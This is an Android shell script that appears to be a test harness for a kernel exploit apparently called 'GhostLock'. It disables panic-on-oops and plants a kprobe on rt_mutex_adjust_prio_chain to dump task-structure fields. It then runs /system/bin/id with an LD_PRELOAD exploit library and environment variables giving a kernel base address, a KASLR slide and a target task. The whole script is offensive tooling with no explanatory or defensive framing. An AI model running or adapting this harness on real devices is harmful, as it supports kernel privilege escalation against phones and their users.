#!/system/bin/sh
# usage: tb_hook.sh <ZBASE> <IDLE>
ZB=$1; IDLE=$2
T=/sys/kernel/tracing
cd $T || exit 1
echo 0 > /proc/sys/kernel/panic_on_oops 2>/dev/null
[ -e events/kprobes/enable ] && echo 0 > events/kprobes/enable 2>/dev/null
for d in events/kprobes/*; do [ -d "$d" ] && echo 0 > "$d/enable" 2>/dev/null; done
sleep 0.6
echo > kprobe_events || { echo clear_failed; exit 1; }
echo 'p:apc rt_mutex_adjust_prio_chain task=%x0 next=%x3 orig=%x2 pbo=+0x8f8(%x0):u64 pc=+0(+0x8f8(%x0)):u64 lk=+0x38(+0x8f8(%x0)):u64 pr=+0x40(+0x8f8(%x0)):u32' > kprobe_events || { echo add_failed; exit 1; }
echo 1 > events/kprobes/apc/enable
echo 1 > tracing_on
echo > trace
rm -f /data/local/tmp/w.out
# detached reader: freeze tracing shortly after the fire and flush to disk
nohup sh -c "sleep 1; echo 0 > $T/tracing_on; cat $T/trace > /data/local/tmp/w.out; sync" >/dev/null 2>&1 &
cd /data/local/tmp
nohup env GHOSTLOCK_NOKALLSYMS=1 GHOSTLOCK_SLIDE_ONLY=1 GHOSTLOCK_SLIDE=1000 \
    GHOSTLOCK_ZBASE=$ZB GHOSTLOCK_TASK=$IDLE \
    LD_PRELOAD=/data/local/tmp/preload.so timeout -s KILL 4 /system/bin/id \
    </dev/null >/dev/null 2>&1 &
echo started
